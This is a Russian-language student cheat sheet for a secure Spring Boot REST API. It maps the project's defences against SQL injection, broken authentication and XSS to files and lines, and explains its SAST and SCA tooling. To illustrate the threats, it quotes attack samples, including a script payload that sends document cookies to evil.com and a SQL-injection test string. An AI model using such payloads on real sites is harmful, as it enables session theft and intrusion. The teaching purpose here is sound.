# Полная шпаргалка по проекту: что, где и на какой строке

Этот файл — твоя карта всего проекта с точными путями к файлам и номерами строк, чтобы на защите за 2 секунды показать преподавателю любую строчку кода и уверенно объяснить, как она работает.

---

## 1. Карта требований: где что реализовано (файл + строки)

### А. Эндпоинты REST API (3 метода)
| Что | Файл | Строки | Что происходит |
|---|---|---|---|
| **1. `POST /auth/login`** | `src/main/java/ru/itmo/ib/secureapi/controller/AuthController.java` | **39–59** | Принимает `@Valid LoginRequest`, ищет пользователя в БД, проверяет пароль через BCrypt, выдает JWT-токен (`200 OK`) или `401 Unauthorized`. |
| **2. `GET /api/data`** | `src/main/java/ru/itmo/ib/secureapi/controller/DataController.java` | **30–37** | Достает все заметки из `NoteRepository.findAll()` и каждую прогоняет через `toSanitizedResponse` (XSS-экранирование). |
| **3. `POST /api/data`** *(свой 3-й метод)* | `src/main/java/ru/itmo/ib/secureapi/controller/DataController.java` | **39–50** | Принимает `@Valid NoteRequest`, берет имя автора из проверенного JWT (`authentication.getName()`, строка **43**), сохраняет заметку в БД и возвращает `201 Created`. |
| **Валидация входных данных (DTO)** | `LoginRequest.java`, `NoteRequest.java` | всё содержимое | `@NotBlank`, `@Size(max = ...)` — отсекают пустые или слишком длинные строки до попадания в логику. |
| **Безопасная обработка ошибок** | `src/main/java/ru/itmo/ib/secureapi/controller/GlobalExceptionHandler.java` | **14–29** | Перехватывает ошибки валидации, экранирует текст ошибки через `HtmlUtils.htmlEscape` и не отдает стектрейс наружу. |

---

### Б. Защита от SQL-инъекций (SQLi — OWASP A03:2021)
| Что | Файл | Строки | Как работает |
|---|---|---|---|
| **Поиск пользователя (константный SQL + `?`)** | `src/main/java/ru/itmo/ib/secureapi/repository/UserRepository.java` | **14–15**, **36–39** | Запрос `"SELECT id, username, password_hash, role FROM users WHERE username = ?"`. Значение `username` передается как параметр `jdbcTemplate.query(FIND_BY_USERNAME_SQL, USER_ROW_MAPPER, username)`. |
| **Сохранение пользователя** | `UserRepository.java` | **20–21**, **46–48** | Параметризованный `INSERT INTO users ... VALUES (?, ?, ?)`. |
| **Чтение и вставка заметок (`PreparedStatement`)** | `src/main/java/ru/itmo/ib/secureapi/repository/NoteRepository.java` | **18–25**, **54–75** | Явный `PreparedStatement` (`ps.setString(1, title)` и т.д. в строках **59–65**). Никакой склейки строк (`+`) в SQL нет. |
| **Тест против SQLi** | `src/test/java/ru/itmo/ib/secureapi/SecureApiIntegrationTest.java` | **55–64** | Отправляет `"' OR '1'='1"` в логин и пароль — проверяет, что сервер возвращает `401 Unauthorized`. |

---

### В. Защита от Broken Authentication (OWASP A07:2021)
| Что | Файл | Строки | Как работает |
|---|---|---|---|
| **Хэширование паролей (BCrypt)** | `src/main/java/ru/itmo/ib/secureapi/config/SecurityConfig.java` | **64–67** | Бин `BCryptPasswordEncoder(12)` — 2¹² = 4096 итераций + автоматическая случайная соль. |
| **Проверка пароля при входе** | `AuthController.java` | **47–49** | `passwordEncoder.matches(request.password(), user.passwordHash())`. При ошибке — единое сообщение `"Invalid username or password"` (защита от перебора существующих логинов). |
| **Начальные пользователи** | `src/main/java/ru/itmo/ib/secureapi/service/DataInitializer.java` | **24–27** | Пароли `student` и `admin` сразу кодируются через `passwordEncoder.encode(...)`, в открытом виде в БД не попадают. |
| **Генерация и проверка подписи JWT** | `src/main/java/ru/itmo/ib/secureapi/security/JwtService.java` | **31–58** | Подписывает токен (`sub`, `role`, `iat`, `exp`) секретным ключом `HMAC-SHA` (минимум 32 байта, проверка в строках **23–26**). Метод `isTokenValid` (строки **51–58**) проверяет подпись и что токен не протух. |
| **Middleware-фильтр JWT** | `src/main/java/ru/itmo/ib/secureapi/security/JwtAuthenticationFilter.java` | **33–70** | Наследуется от `OncePerRequestFilter`. Вытаскивает `Authorization: Bearer <token>` (строки **38–48**), валидирует JWT и кладет пользователя в `SecurityContextHolder` (строки **51–64**). При подделке токена чистит контекст (строки **65–67**). |
| **Правила доступа и Stateless** | `SecurityConfig.java` | **32–61** | Строка **37**: `SessionCreationPolicy.STATELESS`. Строки **43–46**: открыт только `/auth/login`, всё остальное требует аутентификации. Строки **48–57**: при отсутствии токена возвращает JSON `401`. |

---

## 2. Подробнее про защиту от XSS (Cross-Site Scripting)

### В чем суть угрозы XSS даже в REST API?
Многие думают: *«У нас же JSON API, а не HTML-страницы, откуда там XSS?»*. На самом деле:
1. **Stored XSS через API:** злоумышленник отправляет в `POST /api/data` полезную нагрузку вроде `<script>fetch('https://evil.com?c='+document.cookie)</script>` или `<img src=x onerror=alert(1)>`. Бэкенд сохраняет это в БД, а потом другой пользователь (или админ-панель) запрашивает `GET /api/data` и рендерит данные на фронтенде — скрипт выполняется в браузере жертвы!
2. **Отраженный XSS (Reflected XSS) в ошибках:** если API возвращает в теле ошибки непроверенный ввод пользователя (например, имя поля или некорректное значение), а клиент это отображает в DOM, вредоносный код также может выполниться.
3. **MIME-sniffing атаки:** если браузер откроет URL API напрямую и решит «угадать», что ответ похож на HTML, а не на JSON.

### Как именно у нас реализована эшелонированная защита от XSS (4 уровня):
1. **Серверное экранирование всех данных на выходе (Output Encoding):**
   - `DataController.java`, строки **52–60** (`toSanitizedResponse`): все пользовательские поля (`title`, `content`, `author`) пропускаются через встроенную функцию Spring Framework **`HtmlUtils.htmlEscape(...)`**.
   - `AuthController.java`, строка **56**: имя пользователя в ответе логина тоже экранируется через `HtmlUtils.htmlEscape(user.username())`.
   - `GlobalExceptionHandler.java`, строка **18**: сообщения об ошибках валидации экранируются через `HtmlUtils.htmlEscape(...)`.
   - **Что именно делает `HtmlUtils.htmlEscape`:**
     - `<` → `&lt;`
     - `>` → `&gt;`
     - `&` → `&amp;`
     - `"` → `&quot;`
     - `'` → `&#39;`
     В итоге `<script>alert(1)</script>` превращается в безопасный текст `&lt;script&gt;alert(1)&lt;/script&gt;`, который браузер никогда не выполнит как HTML-тег или JS-код.
2. **Запрет на исполнение скриптов и стилей — `Content-Security-Policy`:**
   - `SecurityConfig.java`, строка **39**: `.contentSecurityPolicy(csp -> csp.policyDirectives("default-src 'none'"))`. Даже если кто-то откроет ответ API в браузере как HTML, политика CSP запрещает загрузку и выполнение любых скриптов, стилей и ресурсов.
3. **Защита от MIME-sniffing и legacy XSS-фильтр браузера:**
   - `SecurityConfig.java`, строка **40**: `.xssProtection(xss -> xss.headerValue(XXssProtectionHeaderWriter.HeaderValue.ENABLED_MODE_BLOCK))` выставляет `X-XSS-Protection: 1; mode=block`.
   - Spring Security по умолчанию добавляет `X-Content-Type-Options: nosniff` — запрещает браузеру интерпретировать JSON как HTML.
   - `SecurityConfig.java`, строка **41**: `.frameOptions(frame -> frame.deny())` выставляет `X-Frame-Options: DENY` (запрет встраивания в `<iframe>`, защита от Clickjacking).
4. **Автоматический тест на XSS:**
   - `SecureApiIntegrationTest.java`, строки **84–100**: отправляет в `POST /api/data` одновременно `<script>alert('xss')</script>` и `<img src=x onerror=alert(1)>` и проверяет, что в ответе нет сырых `<script>` / `<img`, а есть `&lt;script&gt;`.

---

## 3. Что такое SAST и SCA, и где они у нас показаны и работают

### Что такое SAST (Static Application Security Testing)
- **Суть:** статический анализ безопасности **исходного кода или скомпилированного байт-кода БЕЗ запуска приложения** (метод «белого ящика»).
- **Зачем нужен:** находит баги и уязвимости на этапе сборки до деплоя — утечки ресурсов, SQL-инъекции, небезопасную криптографию, ошибки работы с исключениями — с точностью до файла и номера строки.
- **Какой инструмент у нас:** **SpotBugs (`4.8.6.6`) + плагин безопасности FindSecBugs (`1.13.0`)**.

#### Где SAST настроен и как доказано, что он работает:
1. **Конфигурация Maven:** `pom.xml`, строки **89–107** — подключен `spotbugs-maven-plugin` с `<effort>Max</effort>`, `<threshold>Low</threshold>`, `<failOnError>true</failOnError>` и плагином `findsecbugs-plugin`.
2. **Фильтр исключений:** `spotbugs-exclude.xml` (весь файл, строки **1–10**) — исключает только информационный маркер `SPRING_ENDPOINT` (который FindSecBugs вешает на любой `@RestController` просто как напоминание) и стандартные Lombok/record предупреждения `EI_EXPOSE_REP`.
3. **Шаг в CI/CD:** `.github/workflows/ci.yml`, строки **40–49** — запускает `./mvnw -B spotbugs:check` и загружает XML-отчет `target/spotbugsXml.xml` в артефакты GitHub Actions (`spotbugs-sast-report`).
4. **Реальное доказательство работы (что он уже поймал и мы исправили):**
   При первом прогоне `spotbugs:check` **реально остановил сборку** и нашел 2 дефекта уровня `Medium`:
   - `CT_CONSTRUCTOR_THROW` в `JwtService.java` (строка **25** выбрасывает `IllegalArgumentException` в конструкторе не-`final` класса — риск Finalizer-атаки в Java). **Исправлено:** класс `JwtService` объявлен как `public final class JwtService` (`JwtService.java`, строка **15**).
   - `OBL_UNSATISFIED_OBLIGATION_EXCEPTION_EDGE` в `NoteRepository.java` (при возникновении исключения после создания `PreparedStatement` в строке **59** ресурс мог не закрыться). **Исправлено:** добавлен блок `try-catch` с явным `ps.close()` (`NoteRepository.java`, строки **60–69**).
   После исправления SAST выдает **`BugInstance size is 0, Error size is 0`**.

---

### Что такое SCA (Software Composition Analysis)
- **Суть:** анализ состава программного обеспечения — проверка **всех сторонних (прямых и транзитивных) библиотек** проекта на известные уязвимости (CVE) из публичных баз вроде **NVD (National Vulnerability Database)** и лицензионные риски.
- **Зачем нужен:** современный проект на 80% состоит из чужих библиотек (`Spring`, `Tomcat`, `Jackson`, `H2` и т.д.). Даже если твой собственный код идеален, уязвимость в старой версии `jackson-databind` или `tomcat` позволяет взломать сервер.
- **Какой инструмент у нас:** **OWASP Dependency-Check (`11.1.1`)**.

#### Где SCA настроен и как доказано, что он работает:
1. **Конфигурация Maven:** `pom.xml`, строки **109–121** — подключен `dependency-check-maven` с порогом **`<failBuildOnCVSS>7</failBuildOnCVSS>`** (любая High/Critical уязвимость с оценкой >= 7.0 по шкале CVSS ломает сборку), отключенным внешним Sonatype OSS Index (`<ossindexAnalyzerEnabled>false</ossindexAnalyzerEnabled>`, т.к. его API теперь требует авторизацию и отдает `401`) и генерацией отчетов в форматах `HTML` и `JSON` по базам **NVD CVE** и **CISA KEV**.
2. **Шаг в CI/CD:** `.github/workflows/ci.yml`, строки **28–32** (кэширование базы NVD) и строки **51–67** (запуск `./mvnw -B org.owasp:dependency-check-maven:check` и выгрузка отчетов `dependency-check-report.html` / `.json` в артефакты GitHub Actions `owasp-dependency-check-report`).
3. **Реальное доказательство работы (что он уже поймал и мы исправили):**
   На самом первом запуске GitHub Actions (`Run #1`) у нас стоял `Spring Boot 3.4.5`. **OWASP Dependency-Check просканировал все `.jar` зависимости, сгенерировал отчет (`owasp-dependency-check-report`) и остановил сборку с кодом `1`**, потому что нашел десятки реальных CVE с `CVSS >= 7.0` в устаревших версиях `spring-boot 3.4.5`, `spring-core 6.2.6`, `spring-security 6.4.5`, `tomcat-embed-core 10.1.40`, `jackson-databind 2.18.3` и `log4j-api 2.24.3`.
   В ответ на это мы обновили `spring-boot-starter-parent` до актуального **`4.2.0`** (`pom.xml`, строка **9**), после чего все критические и высокие уязвимости (`CVSS >= 7.0`) в перечисленных библиотеках исчезли.

---

### Главная разница SAST, SCA и DAST в трех фразах (для защиты):
- **SAST** проверяет **наш собственный код** без его запуска (`SpotBugs + FindSecBugs`).
- **SCA** проверяет **чужие библиотеки/зависимости**, которые мы используем, на известные CVE (`OWASP Dependency-Check`).
- **DAST** тестирует уже **запущенное приложение** снаружи по HTTP (`OWASP ZAP`).
